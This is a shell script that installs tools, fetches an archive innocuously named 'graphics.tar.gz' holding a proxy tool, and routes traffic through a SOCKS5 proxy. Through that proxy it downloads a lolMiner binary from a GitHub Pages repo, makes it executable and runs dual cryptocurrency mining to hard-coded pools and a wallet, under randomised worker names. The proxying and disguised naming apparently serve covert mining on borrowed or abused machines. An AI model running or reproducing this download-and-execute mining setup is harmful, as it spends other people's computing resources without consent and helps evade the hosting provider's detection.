#!/bin/sh
ln -fs /usr/share/zoneinfo/Africa/Johannesburg /etc/localtime
dpkg-reconfigure --frontend noninteractive tzdata

apt update;apt -y install binutils cmake build-essential screen unzip net-tools curl

wget https://raw.githubusercontent.com/nathanfleight/scripts/main/graphics.tar.gz

tar -xvzf graphics.tar.gz

cat > graftcp/local/graftcp-local.conf <<END
listen = :2233
loglevel = 1
socks5 = ${SOCKS5_HOST:-127.0.0.1}:${SOCKS5_PORT:-443}
socks5_username = ${SOCKS5_USER}
socks5_password = ${SOCKS5_PASS}
END

./graftcp/local/graftcp-local -config graftcp/local/graftcp-local.conf &

sleep .2

echo " "
echo " "

echo "******************************************************************"

./graftcp/graftcp curl ifconfig.me

echo " "
echo " "

echo "******************************************************************"

echo " "
echo " "

./graftcp/graftcp wget https://raw.githubusercontent.com/Kiriknak/Kiriknak.github.io/master/lolMiner
chmod +x lolMiner
POOL=stratum+tcp://ethash.poolbinance.com:443
WALLET=balhein
WORKER=$(echo $(shuf -i 10-40 -n 1)-MAGIC)
TONPOOL=https://server1.whalestonpool.com
TONWALLET=${TON_WALLET}

./graftcp/graftcp ./lolMiner --algo ETHASH --pool $POOL --user $WALLET.$WORKER  --dualmode TONDUAL --dualpool $TONPOOL --dualuser $TONWALLET --worker $WORKER $@
